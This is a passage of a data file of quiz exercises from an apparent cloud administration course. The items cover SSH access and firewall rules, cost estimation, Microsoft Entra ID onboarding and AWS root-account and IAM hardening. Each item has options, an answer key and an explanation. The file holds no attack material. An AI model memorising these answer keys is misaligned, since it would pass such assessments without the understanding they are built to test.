          { id: "onenine", label: "192.168.1.10" },
          { id: "pub", label: "203.0.113.25" },
        ],
        answer: ["ten", "oneseven", "onenine"],
        explanation:
          "Lesson 1: the private ranges are 10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16. The server's public address is the one outside all three.",
      },
      {
        id: "tool",
        kind: "single",
        lesson: 3,
        prompt: "The server was built from the Ubuntu image. Which tool should Jamal use to log on?",
        options: [
          { id: "ssh", label: "SSH, for an encrypted command-line session on a Linux server" },
          { id: "rdp", label: "RDP, for a graphical desktop" },
          { id: "dns", label: "DNS, which logs you on by name" },
          { id: "either", label: "Either one, they are the same on any server" },
        ],
        answer: "ssh",
        explanation:
          "Lesson 3: a Linux server is reached with SSH and a Windows server with RDP. Using RDP is why his second attempt would not open.",
      },
      {
        id: "port",
        kind: "single",
        lesson: 3,
        prompt: "Which TCP port must the cloud firewall allow for that tool?",
        options: [
          { id: "22", label: "22" },
          { id: "3389", label: "3389" },
          { id: "443", label: "443" },
          { id: "53", label: "53" },
        ],
        answer: "22",
        explanation:
          "Lesson 3: SSH uses TCP port 22 and RDP uses 3389. Port 443 (HTTPS) is already allowed in the rules, which is why the website might work while SSH does not.",
      },
      {
        id: "rule",
        kind: "single",
        lesson: 1,
        prompt: "Jamal's rules have no allow for port 22, so the default deny blocks it. Which new rule is best?",
        options: [
          { id: "a", label: "Allow TCP 22 from 198.51.100.7/32, his address only" },
          { id: "b", label: "Allow TCP 22 from 0.0.0.0/0, the whole internet" },
          { id: "c", label: "Allow all ports from Any, to be safe" },
          { id: "d", label: "Allow TCP 3389 from 198.51.100.7/32" },
        ],
        answer: "a",
        explanation:
          "Lesson 1 and lesson 3: open the port that is needed, to the one address that needs it. Opening 22 to 0.0.0.0/0 invites constant automated attacks, and 3389 is the wrong port for SSH. A /32 is exactly one address.",
      },
      {
        id: "dns",
        kind: "single",
        lesson: 2,
        prompt: "Later the team adds an A record, www.example.com, pointing at 203.0.113.25. What does that record do?",
        options: [
          { id: "a", label: "It maps the name to that IPv4 address, so people can use the name instead of the number." },
          { id: "b", label: "It makes the name an alias of another name." },
          { id: "c", label: "It says where email for the domain goes." },
          { id: "d", label: "It opens port 22 on the server." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: an A record maps a name to an IPv4 address. A CNAME is the alias and an MX record is for mail. A DNS record never changes firewall rules.",
      },
      {
        id: "json",
        kind: "single",
        lesson: 5,
        prompt: "In the az vm show output, which value is the user name Jamal logs on as?",
        options: [
          { id: "a", label: "azureuser, the adminUsername inside osProfile" },
          { id: "b", label: "vm-web-1, the name of the server" },
          { id: "c", label: "uksouth, the location" },
          { id: "d", label: "UbuntuServer, the offer" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: values sit inside objects, so you read osProfile and then adminUsername. Lesson 3 adds that the user name depends on the image, and the wrong one is a common cause of a refused login.",
      },
      {
        id: "command",
        kind: "single",
        lesson: 3,
        prompt: "Which command is the correct connection example to put in the guide? Jamal has a key at ~/.ssh/cloud-lab.",
        options: [
          { id: "a", label: "ssh -i ~/.ssh/cloud-lab azureuser@203.0.113.25" },
          { id: "b", label: "ssh -i ~/.ssh/cloud-lab azureuser@10.0.1.4" },
          { id: "c", label: "mstsc /v:203.0.113.25" },
          { id: "d", label: "ssh azureuser@198.51.100.7" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the private key stays with Jamal, the user name comes from the image, and the address must be the public one. The private address and RDP's mstsc do not fit, and 198.51.100.7 is Jamal's own address, not the server's.",
      },
      {
        id: "test",
        kind: "single",
        lesson: 3,
        prompt: "After the new rule, Jamal runs Test-NetConnection -ComputerName 203.0.113.25 -Port 22 and sees TcpTestSucceeded: False. What should he check next?",
        options: [
          { id: "a", label: "The firewall rule, the server's public address and whether the server is running" },
          { id: "b", label: "His SSH key and user name" },
          { id: "c", label: "The JSON formatting of the output" },
          { id: "d", label: "Nothing; False means the connection worked" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: False means the port does not answer at all, so look at the firewall (in the cloud group and on the server), the address and whether the server is running. Only when it is True do the user name and key come into play.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the steps of the connection guide in a sensible order.",
        items: [
          { id: "login", label: "Connect with ssh -i, the key, the user name and the public address" },
          { id: "os", label: "Check the operating system to choose SSH or RDP" },
          { id: "port", label: "Test that the port answers" },
          { id: "addr", label: "Find the server's public address" },
          { id: "rule", label: "Allow the port in the cloud firewall from his address only" },
        ],
        answer: ["os", "addr", "rule", "port", "login"],
        explanation:
          "Lesson 3: the first thing to check is the operating system, which gives the tool and the port. Then find the address, open that port narrowly, test it, and only then log on.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-pricing-and-billing-basics",
    slug: "estimate-the-monthly-cost",
    ticket: {
      id: "REQ-3008",
      title: "Estimate the Monthly Cost",
      priority: "Normal",
      from: "Tom Fischer, Project Manager",
      request:
        "Before I ask for budget: roughly what will this web app cost per month, and what could make that number go up? Please work out what the estimate must include, what to assume, and what the risks are.",
      requirements: [
        "Use the official pricing calculator.",
        "Include compute, storage and bandwidth.",
        "State your assumptions.",
        "Name three cost risks.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tom's message",
        kind: "email",
        body:
          "Subject: Budget for the booking web app\n\nHi,\nThe team wants to host the booking web app in the cloud. It will run on one Linux server that is on all the time, with a database on its disk, nightly backups and a public address. We expect about 100 GB of downloads by visitors a month, though it could double after the launch. The team may drop the project after six months if it does not take off.\nThanks, Tom",
      },
      {
        id: "design",
        title: "Draft design from the developers",
        kind: "table",
        body:
          "Part | Detail\nServer | 1 Linux virtual machine, 2 vCPUs, UK South\nOS disk and data disk | 128 GB SSD each\nBackup | Nightly, kept for 30 days\nPublic IP | 1 static address\nOutbound traffic | about 100 GB a month\nMonitoring | Basic metrics and logs",
      },
      {
        id: "bill",
        title: "Last month's bill for a similar test app (example figures)",
        kind: "table",
        body:
          "Service | Share of the bill\nVirtual machines | 52%\nStorage (disks and backup) | 21%\nBandwidth (data out) | 9%\nPublic IP addresses | 5%\nLog storage | 13%",
      },
    ],
    parts: [
      {
        id: "meters",
        kind: "multi",
        lesson: 1,
        prompt: "Which parts of the draft design cost money and must appear in the estimate?",
        options: [
          { id: "vm", label: "The virtual machine's compute" },
          { id: "disks", label: "The two disks" },
          { id: "backup", label: "The nightly backup" },
          { id: "ip", label: "The static public IP address" },
          { id: "egress", label: "Outbound traffic to visitors" },
          { id: "ingress", label: "Data that visitors upload to the app" },
        ],
        answer: ["vm", "disks", "backup", "ip", "egress"],
        explanation:
          "Lesson 1: a service has several meters, so the disks, backup, IP address and outbound traffic are billed separately from the VM. Data coming into the cloud is generally free.",
      },
      {
        id: "hours",
        kind: "single",
        lesson: 4,
        prompt: "The server runs all the time. How many hours a month should the estimate use for it?",
        options: [
          { id: "a", label: "About 730, the usual average month" },
          { id: "b", label: "About 160, a working month" },
          { id: "c", label: "About 24, one day" },
          { id: "d", label: "Zero, because the free tier covers it" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: always-on estimates use about 730 hours a month. A free allowance only applies to listed services and sizes, so it cannot be assumed.",
      },
      {
        id: "model",
        kind: "single",
        lesson: 2,
        prompt: "The team may drop the project after six months. Which pricing option should the estimate start with?",
        options: [
          { id: "a", label: "Pay-as-you-go, because there is no commitment" },
          { id: "b", label: "A three-year reservation, for the biggest discount" },
          { id: "c", label: "Spot capacity, because it is the cheapest" },
          { id: "d", label: "A free trial that renews each year" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a commitment is a bet, and you still pay if you stop using the resource. A new project that may be cancelled stays on pay-as-you-go. Spot can be evicted, which suits an interruptible batch job, not a booking site.",
      },
      {
        id: "assumptions",
        kind: "multi",
        lesson: 4,
        prompt: "Which of these belong in the written assumptions next to the estimate?",
        options: [
          { id: "region", label: "Region and operating system: UK South, Linux" },
          { id: "size", label: "VM size and hours: 2 vCPUs, 730 hours a month" },
          { id: "traffic", label: "Outbound traffic: about 100 GB a month" },
          { id: "pay", label: "Pricing option: pay-as-you-go, no commitment" },
          { id: "promise", label: "That the total is a guaranteed price" },
        ],
        answer: ["region", "size", "traffic", "pay"],
        explanation:
          "Lesson 4: the assumptions matter as much as the total, and the region, operating system, hours and traffic all change the price. The estimate is a forecast, never a promise.",
      },
      {
        id: "table",
        kind: "table",
        lesson: 1,
        prompt: "For each item in the design, pick the unit it is billed in.",
        columns: ["Billed in"],
        rows: [
          { id: "vm", label: "Virtual machine compute", cells: [{ id: "vm-unit", column: "Billed in" }] },
          { id: "disk", label: "Managed disks", cells: [{ id: "disk-unit", column: "Billed in" }] },
          { id: "out", label: "Outbound traffic", cells: [{ id: "out-unit", column: "Billed in" }] },
        ],
        options: [
          { id: "hours", label: "Hours the resource runs, at a rate set by its size" },
          { id: "gbmonth", label: "Gigabytes provisioned per month" },
          { id: "gbout", label: "Gigabytes sent out to the internet" },
        ],
        answer: { "vm-unit": "hours", "disk-unit": "gbmonth", "out-unit": "gbout" },
        explanation:
          "Lesson 1: compute is billed for the time a resource runs or is allocated, storage per gigabyte per month, and data transfer per gigabyte that leaves the cloud.",
      },
      {
        id: "risks",
        kind: "multi",
        lesson: 5,
        prompt: "Tom asked what could make the bill rise. Which are real cost risks for this app?",
        options: [
          { id: "traffic", label: "Traffic doubles after the launch, so outbound data doubles" },
          { id: "left", label: "A test server or disk is left running after the project ends" },
          { id: "logs", label: "Log storage keeps growing with no limit" },
          { id: "dealloc", label: "Deallocating the server when it is not needed" },
          { id: "tags", label: "Resources with no owner tag, so nobody notices the charge" },
        ],
        answer: ["traffic", "left", "logs", "tags"],
        explanation:
          "Lessons 1, 3 and 5: growth in traffic, forgotten resources, unlimited logs and untagged resources all push the bill up unseen. Deallocating a VM that is not in use stops its compute charge, so it lowers cost.",
      },
      {
        id: "first-look",
        kind: "single",
        lesson: 5,
        prompt: "In the example bill, one line is far bigger than the rest. What is the best first step in Cost analysis?",
        options: [
          { id: "a", label: "Group by service to see the big items, then by resource group or tag to find the owner" },
          { id: "b", label: "Look only at the monthly total" },
          { id: "c", label: "Delete the smallest line first" },
          { id: "d", label: "Wait for the next bill" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: group by service first, then by resource group or tag to see who owns it. Daily costs show the day something changed, and a total on its own hides the trend.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps of building and sharing the estimate in a sensible order.",
        items: [
          { id: "share", label: "Save the estimate and share it with the assumptions" },
          { id: "compare", label: "Compare options, changing one thing at a time" },
          { id: "list", label: "List every part of the design: compute, disks, backup, IP, traffic" },
          { id: "enter", label: "Enter each part in the pricing calculator with honest usage" },
          { id: "alert", label: "Suggest a budget alert for the real deployment" },
        ],
        answer: ["list", "enter", "compare", "share", "alert"],
        explanation:
          "Lessons 3 to 5: start from the full design, enter honest usage, change one thing at a time to compare, then share the estimate with its assumptions. A budget alert catches a surprise early once the app is live.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "microsoft-entra-id-tenants-users-and-groups",
    slug: "onboard-the-new-starters",
    ticket: {
      id: "REQ-3010",
      title: "Onboard the New Starters",
      priority: "Normal",
      from: "Grace Liu, HR Coordinator",
      request:
        "Five people start Monday and a contractor joins for a month. They need accounts and the right access to Finance apps. Work through the evidence and settle how you will set them up in Microsoft Entra ID.",
      requirements: [
        "Create five users.",
        "Add them to the Finance group.",
        "Invite the contractor as a guest.",
        "Assign licenses.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Grace's message",
        kind: "email",
        body:
          "Subject: Monday starters\n\nHi,\nFive people join Finance on Monday: Ana Silva, Ben Okoye, Chen Wei, Dara Cole and Eli Park. Sam Reyes from Fabrikam is a contractor for one month and only needs the Finance reporting app. Our domain is contoso.com. Everyone is based in the UK except Sam. Please make sure they can sign in and open Microsoft 365 on day one.\nThanks, Grace",
      },
      {
        id: "tenant",
        title: "Tenant details (example data)",
        kind: "table",
        body:
          "Item | Value\nTenant initial domain | contoso.onmicrosoft.com\nVerified custom domain | contoso.com\nGroup | SG-Finance-Users (assigned membership, no owner)\nMicrosoft 365 licenses | 20 seats, 18 assigned\nEntra ID plan | P1",
      },
      {
        id: "note",
        title: "Your own notes",
        kind: "note",
        body:
          "Check which tenant the CLI is signed in to before creating anything.\nSam has no account here: invite, do not create.\nSam's work ends in one month.",
      },
    ],
    parts: [
      {
        id: "what-is-entra",
        kind: "multi",
        lesson: 1,
        prompt: "Before you start, which statements about Microsoft Entra ID are correct?",
        options: [
          { id: "tenant", label: "A tenant is one dedicated instance of Entra ID, identified by a tenant ID" },
          { id: "rename", label: "It was called Azure Active Directory until it was renamed in 2023" },
          { id: "roles", label: "Entra roles control the directory; Azure roles control Azure resources" },
          { id: "gpo", label: "It has domain controllers and Group Policy like Windows Active Directory" },
          { id: "same", label: "A Global Administrator automatically manages every Azure subscription resource" },
        ],
        answer: ["tenant", "rename", "roles"],
        explanation:
          "Lesson 1: Entra ID is a cloud identity service, not Active Directory moved to the cloud, and its roles are separate from Azure RBAC roles.",
      },
      {
        id: "right-tenant",
        kind: "single",
        lesson: 1,
        prompt: "Which command shows the tenant and account the Azure CLI is signed in to?",
        options: [
          { id: "a", label: "az account show --query \"{tenant:tenantId, user:user.name}\" --output table" },
          { id: "b", label: "az ad user list" },
          { id: "c", label: "az group list" },
          { id: "d", label: "az ad group create" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: confirm the tenant before creating or deleting identities, because administrators who work with several customers mix them up.",
      },
      {
        id: "upn",
        kind: "single",
        lesson: 2,
        prompt: "Which user principal name is right for Ana Silva, using the verified domain?",
        options: [
          { id: "a", label: "ana.silva@contoso.com" },
          { id: "b", label: "ana.silva@contoso.co" },
          { id: "c", label: "ana silva" },
          { id: "d", label: "ana.silva@fabrikam.example" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the UPN looks like an email address. A wrong domain is a common mistake and leaves the user unable to sign in.",
      },
      {
        id: "user-properties",
        kind: "multi",
        lesson: 2,
        prompt: "Which things should be set or done when you create each of the five users?",
        options: [
          { id: "usage", label: "Set usage location to United Kingdom so a license can be assigned" },
          { id: "dept", label: "Fill in the department as Finance" },
          { id: "temp", label: "Use a temporary password and require a change at first sign-in" },
          { id: "chat", label: "Send the password to each person by chat" },
          { id: "admin", label: "Give each of them an Entra administrator role in case they need it" },
        ],
        answer: ["usage", "dept", "temp"],
        explanation:
          "Lesson 2: usage location is needed before licensing, a temporary password must be changed at first sign-in and never sent by chat, and most staff should hold no Entra role.",
      },
      {
        id: "create-command",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps for creating one user and checking the result in order.",
        items: [
          { id: "show", label: "Find the user by UPN with az ad user show to confirm the object ID" },
          { id: "tenant", label: "Confirm you are in the right tenant" },
          { id: "create", label: "Run az ad user create with the display name, UPN and a temporary password" },
        ],
        answer: ["tenant", "create", "show"],
        explanation:
          "Lesson 2: check the tenant first, create the account with a forced password change, then look it up by UPN to confirm it.",
      },
      {
        id: "group-type",
        kind: "table",
        lesson: 3,
        prompt: "Decide how each group should be set up for this job.",
        columns: ["Choice"],
        rows: [
          { id: "type", label: "Group type for access to Finance apps", cells: [{ id: "type-c", column: "Choice" }] },
          { id: "membership", label: "Membership for these five starters, since department may be blank at first", cells: [{ id: "membership-c", column: "Choice" }] },
          { id: "owner", label: "The group currently has no owner", cells: [{ id: "owner-c", column: "Choice" }] },
        ],
        options: [
          { id: "sec", label: "Security group" },
          { id: "assigned", label: "Assigned: add the people yourself" },
          { id: "setowner", label: "Set an owner so the group is not abandoned" },
          { id: "m365", label: "Microsoft 365 group" },
          { id: "ignore", label: "Leave it, owners are optional" },
        ],
        answer: { "type-c": "sec", "membership-c": "assigned", "owner-c": "setowner" },
        explanation:
          "Lesson 3: a security group grants access to apps. A dynamic rule that depends on a blank property silently drops people, so assigned membership is safe here. Every group should have an owner.",
      },
      {
        id: "group-commands",
        kind: "multi",
        lesson: 3,
        prompt: "Which commands add a user to SG-Finance-Users and check who is in it?",
        options: [
          { id: "add", label: "az ad group member add --group \"SG-Finance-Users\" --member-id <user-object-id>" },
          { id: "list", label: "az ad group member list --group \"SG-Finance-Users\" --query \"[].displayName\" --output table" },
          { id: "create", label: "az ad group create --display-name \"SG-Finance-Users\" (to add a member to an existing group)" },
          { id: "user", label: "az ad user create (to add a member to a group)" },
        ],
        answer: ["add", "list"],
        explanation:
          "Lesson 3: member add puts a user in the group and member list shows who is there. Creating a group again does not add anyone.",
      },
      {
        id: "dynamic",
        kind: "single",
        lesson: 3,
        prompt: "Priya later asks to make Finance membership automatic. Which is the correct dynamic rule and requirement?",
        options: [
          { id: "a", label: "user.department -eq \"Finance\", and it needs Entra ID P1" },
          { id: "b", label: "user.department -eq \"Finance\", and it works on the Free tier" },
          { id: "c", label: "user.location -eq \"Finance\", and it needs no license" },
          { id: "d", label: "Dynamic groups cannot use user properties" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: dynamic user groups use rules on properties such as department and need Entra ID P1. People with a blank department would fall out of the group.",
      },
      {
        id: "guest",
        kind: "multi",
        lesson: 4,
        prompt: "Sam Reyes is from another organization. Which actions are right?",
        options: [
          { id: "invite", label: "Invite Sam as a guest with New-MgInvitation, so Sam signs in with their own account" },
          { id: "accept", label: "Expect Sam to accept the invitation email before anything works" },
          { id: "limit", label: "Add Sam only to the group for the Finance reporting app" },
          { id: "create", label: "Create a full member account with a contoso.com password for Sam" },
          { id: "all", label: "Add Sam to every Finance group so access never blocks them" },
        ],
        answer: ["invite", "accept", "limit"],
        explanation:
          "Lesson 4: a guest uses their own organization's sign-in, must accept the invitation, and has no access until granted. Give only what the project needs.",
      },
      {
        id: "guest-end",
        kind: "single",
        lesson: 4,
        prompt: "Sam leaves after one month. What should you do now so access really ends?",
        options: [
          { id: "a", label: "Note the end date and set an expiry or review date, so the guest is removed when the work ends" },
          { id: "b", label: "Nothing: guest accounts expire by themselves" },
          { id: "c", label: "Wait for Sam to ask for removal" },
          { id: "d", label: "Keep the guest, because deleting guests breaks Finance" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: guests that are forgotten last for years. An end date, or an access review on P2, brings the access to a close.",
      },
      {
        id: "guest-upn",
        kind: "single",
        lesson: 4,
        prompt: "In the directory, which user principal name marks Sam as an external guest?",
        options: [
          { id: "a", label: "sam_fabrikam.example#EXT#@contoso.onmicrosoft.com" },
          { id: "b", label: "sam@contoso.com" },
          { id: "c", label: "sam.reyes" },
          { id: "d", label: "sam@contoso.onmicrosoft.com" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: guests have a UPN containing #EXT#, which marks them as external.",
      },
      {
        id: "license-seats",
        kind: "single",
        lesson: 5,
        prompt: "The tenant has 20 Microsoft 365 seats with 18 assigned. How many can you give out Monday?",
        options: [
          { id: "a", label: "2 seats, so you must free 3 or buy more before all five employees are licensed" },
          { id: "b", label: "20 seats, because assigned seats are shared" },
          { id: "c", label: "5 seats, because every license is unlimited" },
          { id: "d", label: "0 seats, because licenses are only for guests" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: each assigned user uses one seat. Running out is a common mistake that stops the next starter from working, and the leaver's old license should be removed to free a seat.",
      },
      {
        id: "license-method",
        kind: "multi",
        lesson: 5,
        prompt: "Which are good ways to license the five starters?",
        options: [
          { id: "group", label: "Assign the license to the Finance group (group-based licensing, which needs P1)" },
          { id: "check", label: "Check the group's licensing page for errors such as a missing usage location or no free seats" },
          { id: "usage", label: "Set usage location first" },
          { id: "skip", label: "Skip licenses, since an account is enough to open Microsoft 365" },
        ],
        answer: ["group", "check", "usage"],
        explanation:
          "Lesson 5: licenses unlock the apps, not the account. Group-based licensing saves manual work, and removing someone from the group frees their seat.",
      },
      {
        id: "domain-verify",
        kind: "order",
        lesson: 5,
        prompt: "If contoso.com were not yet verified, put the steps for adding it in order.",
        items: [
          { id: "verify", label: "Select Verify once the DNS change has spread" },
          { id: "txt", label: "Create the TXT record at the DNS host with the name and value Entra shows" },
          { id: "add", label: "Add contoso.com under Custom domain names" },
          { id: "upn", label: "Change user UPNs to the new domain and tell the users" },
        ],
        answer: ["add", "txt", "verify", "upn"],
        explanation:
          "Lesson 5: prove ownership with a TXT record, wait for DNS, verify, and only then move UPNs to the domain. Deleting the record later can break the verified status.",
      },
      {
        id: "record",
        kind: "multi",
        lesson: 5,
        prompt: "Which lines belong in the short record of access granted that Grace asked for?",
        options: [
          { id: "users", label: "Five named members in contoso.com, department Finance, usage location United Kingdom" },
          { id: "grp", label: "Membership of SG-Finance-Users, which now has an owner" },
          { id: "guest", label: "Sam Reyes as a guest with only the Finance reporting app, end date one month away" },
          { id: "pw", label: "Each person's temporary password" },
          { id: "lic", label: "Licenses assigned through the group, with seats checked" },
        ],
        answer: ["users", "grp", "guest", "lic"],
        explanation:
          "Lessons 2 to 5: the record shows who has what and until when. Passwords are never written down or sent in plain text.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "aws-iam-users-roles-and-policies",
    slug: "lock-down-the-aws-root-account",
    ticket: {
      id: "INC-3012",
      title: "Lock Down the AWS Account",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "Developers are using the root login on our AWS account. Work through the evidence and settle how to secure root and replace daily use with least-privilege access.",
      requirements: [
        "Enable MFA on root.",
        "Stop using root for daily work.",
        "Create a role for developers.",
        "Explain the policy you wrote.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Nina's message",
        kind: "email",
        body:
          "Subject: Root login in use\n\nThe sign-in log shows the root user signing in most days, and a root access key was created last year. Developers need to look at storage and servers in the example account (111122223333) but must not change or delete anything. Production access is wanted for a contractor from another account (999988887777) for a few hours at a time. Please fix it today and write down how staff should sign in.\nThanks, Nina",
      },
      {
        id: "summary",
        title: "Account findings (example data)",
        kind: "table",
        body:
          "Check | Result\nRoot MFA enabled | No\nRoot access keys | 1 active\nRoot sign-ins last 30 days | 22\nIAM users | ana.silva, ben.okoye (policies attached to each user)\nGroups | none",
      },
      {
        id: "draft-policy",
        title: "Draft developer policy (example)",
        kind: "log",
        body:
          "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Effect\": \"Allow\",\n      \"Action\": [\"s3:Get*\", \"s3:List*\", \"ec2:Describe*\"],\n      \"Resource\": \"*\"\n    }\n  ]\n}",
      },
      {
        id: "note",
        title: "Your own notes",
        kind: "note",
        body:
          "Group to create: Developers.\nRole for the contractor: ContractorReadOnlyRole.\nAccount IDs are examples only.\nNo secrets or keys go in the procedure.",
      },
    ],
    parts: [
      {
        id: "root-facts",
        kind: "multi",
        lesson: 1,
        prompt: "Which statements about the root user are correct?",
        options: [
          { id: "all", label: "It has complete access to the account, and IAM policies cannot limit it" },
          { id: "few", label: "It should be used only for the few tasks that need it, such as changing account settings" },
          { id: "mfa", label: "It should have a strong unique password and multi-factor authentication" },
          { id: "keys", label: "It should be given access keys so scripts can run as root" },
          { id: "policy", label: "A deny policy attached to a group can stop it" },
        ],
        answer: ["all", "few", "mfa"],
        explanation:
          "Lesson 1: root is unrestricted, so keep it for rare tasks and protect it with MFA. Do not create access keys for it.",
      },
      {
        id: "root-order",
        kind: "order",
        lesson: 1,
        prompt: "Put the steps for securing the root user in the safest order.",
        items: [
          { id: "stop", label: "Tell developers to stop signing in as root" },
          { id: "keys", label: "Delete the root access key" },
          { id: "mfa", label: "Sign in as root once and turn on MFA" },
          { id: "check", label: "Check the account summary shows root MFA enabled" },
        ],
        answer: ["mfa", "check", "keys", "stop"],
        explanation:
          "Lesson 1: protect root with MFA first and confirm it, remove its access keys, then move everyone to everyday identities.",
      },
      {
        id: "check-mfa",
        kind: "single",
        lesson: 1,
        prompt: "Which command checks whether root has MFA enabled?",
        options: [
          { id: "a", label: "aws iam get-account-summary --query \"SummaryMap.AccountMFAEnabled\"" },
          { id: "b", label: "aws sts get-caller-identity" },
          { id: "c", label: "aws iam list-users" },
          { id: "d", label: "aws iam create-user --user-name root" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the account summary reports AccountMFAEnabled. get-caller-identity only says who you are signed in as.",
      },
      {
        id: "root-email",
        kind: "single",
        lesson: 1,
        prompt: "Which email address should be the root sign-in address?",
        options: [
          { id: "a", label: "A shared mailbox the company controls" },
          { id: "b", label: "The personal email of the developer who opened the account" },
          { id: "c", label: "Any address, since MFA protects it" },
          { id: "d", label: "No address is needed for root" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: use a shared mailbox you control so a leaver does not take the account with them.",
      },
      {
        id: "group-not-user",
        kind: "single",
        lesson: 1,
        prompt: "Policies are attached to each IAM user. What is the better arrangement?",
        options: [
          { id: "a", label: "Put the users in a Developers group and attach the policy to the group" },
          { id: "b", label: "Share one IAM user between all developers" },
          { id: "c", label: "Put the Developers group inside an Admins group" },
          { id: "d", label: "Attach AdministratorAccess to every user" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: attach permissions to groups. A group cannot contain another group, and a shared user means no action can be traced to a person.",
      },
      {
        id: "policy-elements",
        kind: "table",
        lesson: 2,
        prompt: "Match each part of the draft policy to the element that holds it.",
        columns: ["Element"],
        rows: [
          { id: "r1", label: "Allow", cells: [{ id: "r1-c", column: "Element" }] },
          { id: "r2", label: "s3:Get*, s3:List*, ec2:Describe*", cells: [{ id: "r2-c", column: "Element" }] },
          { id: "r3", label: "2012-10-17", cells: [{ id: "r3-c", column: "Element" }] },
        ],
        options: [
          { id: "effect", label: "Effect" },
          { id: "action", label: "Action" },
          { id: "version", label: "Version" },
          { id: "resource", label: "Resource" },
          { id: "principal", label: "Principal" },
        ],
        answer: { "r1-c": "effect", "r2-c": "action", "r3-c": "version" },
        explanation:
          "Lesson 2: Effect is Allow or Deny, Action lists the API operations, and Version is the policy language version.",
      },
      {
        id: "draft-does",
        kind: "multi",
        lesson: 2,
        prompt: "What does the draft developer policy let a member do, once attached to a group?",
        options: [
          { id: "get", label: "Read objects and list buckets in S3" },
          { id: "desc", label: "Describe EC2 instances" },
          { id: "del", label: "Delete objects in S3" },
          { id: "stop", label: "Stop or terminate EC2 instances" },
        ],
        answer: ["get", "desc"],
        explanation:
          "Lesson 2: everything is denied by default, so only the wildcard Get, List and Describe actions are allowed. Nothing changes or deletes.",
      },
      {
        id: "bad-policy",
        kind: "single",
        lesson: 2,
        prompt: "A colleague suggests \"Action\": \"*\" and \"Resource\": \"*\" so it works first time. What is wrong with that?",
        options: [
          { id: "a", label: "It is full administrator access, far beyond what developers need" },
          { id: "b", label: "It is not valid JSON" },
          { id: "c", label: "It only works for the root user" },
          { id: "d", label: "It cannot be attached to a group" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: that combination grants everything. Write the narrowest actions that do the job.",
      },
      {
        id: "policy-kind",
        kind: "single",
        lesson: 2,
        prompt: "The draft will be written once and attached to the Developers group, and reused later. Which kind of policy is it?",
        options: [
          { id: "a", label: "A customer managed policy" },
          { id: "b", label: "An AWS managed policy" },
          { id: "c", label: "An inline policy on one user" },
          { id: "d", label: "A resource-based policy" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a policy you write and reuse is customer managed. AWS managed policies are written by AWS, and inline ones live inside one identity.",
      },
      {
        id: "create-attach",
        kind: "single",
        lesson: 2,
        prompt: "Which pair of commands creates the policy from the file and attaches it to the group?",
        options: [
          { id: "a", label: "aws iam create-policy --policy-name DeveloperReadOnly --policy-document file://developer-readonly.json, then aws iam attach-group-policy --group-name Developers --policy-arn <policy-arn>" },
          { id: "b", label: "aws iam create-group --group-name DeveloperReadOnly, then aws iam attach-user-policy" },
          { id: "c", label: "aws sts assume-role --role-arn <arn>, then aws iam create-policy" },
          { id: "d", label: "aws iam create-user --user-name Developers, then aws iam delete-policy" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: create-policy makes the document, and attach-group-policy gives it to every member of the group.",
      },
      {
        id: "role-policies",
        kind: "table",
        lesson: 3,
        prompt: "For the contractor's role, say which policy answers each question.",
        columns: ["Policy"],
        rows: [
          { id: "q1", label: "Who may assume the role (the contractor's account)", cells: [{ id: "q1-c", column: "Policy" }] },
          { id: "q2", label: "What the role can do once assumed", cells: [{ id: "q2-c", column: "Policy" }] },
        ],
        options: [
          { id: "trust", label: "Trust policy" },
          { id: "perm", label: "Permission policy" },
          { id: "boundary", label: "Permission boundary" },
          { id: "session", label: "Session policy" },
        ],
        answer: { "q1-c": "trust", "q2-c": "perm" },
        explanation:
          "Lesson 3: the trust policy says who may assume the role. The permission policies say what it can do.",
      },
      {
        id: "role-why",
        kind: "single",
        lesson: 3,
        prompt: "Why give the contractor a role instead of an IAM user with access keys?",
        options: [
          { id: "a", label: "Assuming a role gives temporary credentials that expire, so a leaked set stops working" },
          { id: "b", label: "Roles have a permanent password that is easier to remember" },
          { id: "c", label: "Roles cannot be limited in what they do" },
          { id: "d", label: "Roles remove the need for a trust policy" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: STS issues short-lived credentials, which is safer than long-term keys.",
      },
      {
        id: "assume-order",
        kind: "order",
        lesson: 3,
        prompt: "Put the steps for setting up and using the contractor role in order.",
        items: [
          { id: "assume", label: "The contractor assumes the role with aws sts assume-role" },
          { id: "attach", label: "Attach the ReadOnlyAccess permission policy to the role" },
          { id: "create", label: "Create the role with a trust policy for the contractor's account" },
          { id: "who", label: "Confirm the identity with aws sts get-caller-identity" },
        ],
        answer: ["create", "attach", "assume", "who"],
        explanation:
          "Lesson 3: create the role with its trust policy, give it permissions, then assume it and check who you are.",
      },
      {
        id: "trust-mistake",
        kind: "single",
        lesson: 3,
        prompt: "Which trust policy is the dangerous mistake for the contractor role?",
        options: [
          { id: "a", label: "A Principal of \"*\", so any account can assume the role" },
          { id: "b", label: "A Principal naming only the contractor's account with sts:AssumeRole" },
